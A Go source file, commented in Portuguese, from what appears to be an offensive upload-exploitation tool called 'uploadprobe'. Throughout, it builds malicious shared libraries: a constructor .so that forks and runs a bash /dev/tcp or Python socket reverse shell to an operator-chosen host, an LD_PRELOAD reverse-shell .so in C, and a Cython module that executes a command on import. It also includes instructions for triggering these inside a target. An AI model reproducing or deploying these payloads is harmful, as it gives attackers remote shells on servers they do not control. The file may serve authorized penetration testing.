package main

import (
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
)

func soModName(o *options) string {
	base := o.name
	if base == "" {
		base = nomeBase
	}
	base = filepath.Base(base)
	base = strings.TrimSuffix(base, filepath.Ext(base))
	limpo := make([]rune, 0, len(base))
	for i, r := range base {
		switch {
		case r >= 'a' && r <= 'z', r >= 'A' && r <= 'Z', r == '_':
			limpo = append(limpo, r)
		case r >= '0' && r <= '9' && i > 0:
			limpo = append(limpo, r)
		default:
			limpo = append(limpo, '_')
		}
	}
	if len(limpo) == 0 {
		return nomeBase
	}
	return string(limpo)
}

func soCmd(o *options) string {
	if o.lhost == "" {
		return o.cmd
	}
	return fmt.Sprintf("bash -c 'bash -i >& /dev/tcp/%s/%d 0>&1' 2>/dev/null || "+
		"python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"%s\",%d));"+
		"[os.dup2(s.fileno(),f) for f in(0,1,2)];subprocess.call([\"/bin/sh\",\"-i\"])'",
		o.lhost, o.lport, o.lhost, o.lport)
}

func cStrLit(s string) string {
	r := strings.NewReplacer("\\", "\\\\", "\"", "\\\"", "\n", "\\n", "\r", "\\r", "\t", "\\t")
	return "\"" + r.Replace(s) + "\""
}

func fonteSoCtor(o *options) string {
	return "/* uploadprobe: .so que executa ao ser carregado (dlopen / import / LD_PRELOAD).\n" +
		"   gcc -shared -fPIC -o " + soModName(o) + ".so " + soModName(o) + ".c   */\n" +
		"#define _GNU_SOURCE\n#include <stdlib.h>\n#include <unistd.h>\n\n" +
		"static const char *uploadprobe_cmd = " + cStrLit(soCmd(o)) + ";\n\n" +
		"__attribute__((constructor)) static void uploadprobe_init(void) {\n" +
		"    if (fork() == 0) {            /* o pai volta: não mata o worker do alvo */\n" +
		"        setsid();\n" +
		"        execl(\"/bin/sh\", \"sh\", \"-c\", uploadprobe_cmd, (char *)0);\n" +
		"        _exit(0);\n" +
		"    }\n}\n\n" +
		"/* import como módulo Python: o constructor já rodou no dlopen. */\n" +
		"void *PyInit_" + soModName(o) + "(void) { return 0; }\n"
}

func fonteSoPreload(o *options) string {
	return repLH(o, "/* uploadprobe: reverse shell .so. gcc -shared -fPIC -o rev.so rev.c */\n"+
		"#include <stdlib.h>\n#include <unistd.h>\n#include <sys/socket.h>\n#include <netinet/in.h>\n#include <arpa/inet.h>\n"+
		"__attribute__((constructor)) void init(){\n"+
		"  int s=socket(AF_INET,SOCK_STREAM,0);struct sockaddr_in a;\n"+
		"  a.sin_family=AF_INET;a.sin_port=htons(LPORT);a.sin_addr.s_addr=inet_addr(\"LHOST\");\n"+
		"  if(connect(s,(struct sockaddr*)&a,sizeof(a))==0){dup2(s,0);dup2(s,1);dup2(s,2);execl(\"/bin/sh\",\"sh\",\"-i\",NULL);}\n}\n")
}

func compilarSO(mod, fonte string) ([]byte, string, error) {
	cc := primeiroCC()
	if cc == "" {
		return nil, "", fmt.Errorf("gcc/cc não encontrado no PATH — instale build-essential ou compile a receita à mão")
	}
	dir, err := os.MkdirTemp("", "uploadprobe-so-")
	if err != nil {
		return nil, "", err
	}
	defer os.RemoveAll(dir)

	src := filepath.Join(dir, mod+".c")
	out := filepath.Join(dir, mod+".so")
	if err := os.WriteFile(src, []byte(fonte), 0o644); err != nil {
		return nil, "", err
	}
	cmd := exec.Command(cc, "-shared", "-fPIC", "-o", out, src)
	if saida, err := cmd.CombinedOutput(); err != nil {
		return nil, "", fmt.Errorf("%s falhou: %v: %s", cc, err, strings.TrimSpace(string(saida)))
	}
	b, err := os.ReadFile(out)
	if err != nil {
		return nil, "", err
	}
	return b, cc, nil
}

func buildSoCtor(o *options) ([]byte, string, error) {
	b, cc, err := compilarSO(soModName(o), fonteSoCtor(o))
	if err != nil {
		return nil, "", err
	}
	nota := fmt.Sprintf("compilado com %s (%d bytes). Executa no dlopen — dispare o carregamento do plugin (-check na rota que carrega o módulo).", cc, len(b))
	if o.lhost == "" {
		nota += " " + exigeRev(o)
	}
	return b, nota, nil
}

func buildSoPreload(o *options) ([]byte, string, error) {
	if o.lhost == "" {
		return nil, "", fmt.Errorf("so-preload é reverse shell puro: sem -lhost o .so conectaria em lugar nenhum — passe -lhost/-lport")
	}
	b, cc, err := compilarSO(soModName(o), fonteSoPreload(o))
	if err != nil {
		return nil, "", err
	}
	return b, fmt.Sprintf("compilado com %s (%d bytes). Dispare com LD_PRELOAD=./%s <binário>, ou sobrescreva um .so que o alvo carrega. Suba um revlistener em %s:%d antes.",
		cc, len(b), soModName(o)+".so", o.lhost, o.lport), nil
}

func primeiroCC() string {
	for _, c := range []string{"gcc", "cc", "clang"} {
		if p, err := exec.LookPath(c); err == nil {
			return p
		}
	}
	return ""
}

func buildCythonSO(o *options) ([]byte, string, error) {
	py := o.pyBin
	if py == "" {
		py = "python3"
	}
	if _, err := exec.LookPath(py); err != nil {
		return nil, "", fmt.Errorf("interpretador %q não encontrado (use -py /caminho/pythonX.Y)", py)
	}
	ver, err := saidaDe(py, "-c", "import sys;print('%d.%d'%sys.version_info[:2])")
	if err != nil {
		return nil, "", fmt.Errorf("%s não respondeu: %v", py, err)
	}
	if o.pyVer != "" && ver != o.pyVer {
		return nil, "", fmt.Errorf("o alvo roda Python %s e %s é %s — o .so do Cython é preso à versão. Instale python%s + cython e passe -py python%s",
			o.pyVer, py, ver, o.pyVer, o.pyVer)
	}
	if _, err := saidaDe(py, "-m", "cython", "--version"); err != nil {
		return nil, "", fmt.Errorf("cython ausente em %s (Python %s): pip install cython", py, ver)
	}
	inc, err := saidaDe(py, "-c", "import sysconfig;print(sysconfig.get_paths()['include'])")
	if err != nil {
		return nil, "", err
	}
	if _, err := os.Stat(filepath.Join(inc, "Python.h")); err != nil {
		return nil, "", fmt.Errorf("headers de desenvolvimento ausentes (%s/Python.h): instale python%s-dev", inc, ver)
	}
	cc := primeiroCC()
	if cc == "" {
		return nil, "", fmt.Errorf("gcc/cc não encontrado no PATH")
	}
	dir, err := os.MkdirTemp("", "uploadprobe-cy-")
	if err != nil {
		return nil, "", err
	}
	defer os.RemoveAll(dir)

	mod := soModName(o)
	pyx := filepath.Join(dir, mod+".pyx")
	cfile := filepath.Join(dir, mod+".c")
	out := filepath.Join(dir, mod+".so")
	if err := os.WriteFile(pyx, []byte(fontePyx(o)), 0o644); err != nil {
		return nil, "", err
	}
	if saida, err := exec.Command(py, "-m", "cython", "-3", pyx, "-o", cfile).CombinedOutput(); err != nil {
		return nil, "", fmt.Errorf("cython falhou: %v: %s", err, strings.TrimSpace(string(saida)))
	}
	args := []string{"-shared", "-fPIC", "-I" + inc, "-o", out, cfile}
	if saida, err := exec.Command(cc, args...).CombinedOutput(); err != nil {
		return nil, "", fmt.Errorf("%s falhou: %v: %s", cc, err, strings.TrimSpace(string(saida)))
	}
	b, err := os.ReadFile(out)
	if err != nil {
		return nil, "", err
	}
	nota := fmt.Sprintf("módulo Cython para Python %s (%d bytes), símbolo PyInit_%s. Executa quando o alvo IMPORTA o módulo — dispare a rota que carrega o plugin.", ver, len(b), mod)
	if o.pyVer == "" {
		nota += " ATENÇÃO: sem -pyver, ninguém checou se o alvo roda Python " + ver + "."
	}
	return b, nota, nil
}

func fontePyx(o *options) string {
	return "# uploadprobe: módulo Cython. O código de topo roda no import do .so.\n" +
		"import os\n" +
		"os." + pyRun(o) + "\n"
}

func saidaDe(bin string, args ...string) (string, error) {
	b, err := exec.Command(bin, args...).Output()
	if err != nil {
		return "", err
	}
	return strings.TrimSpace(string(b)), nil
}
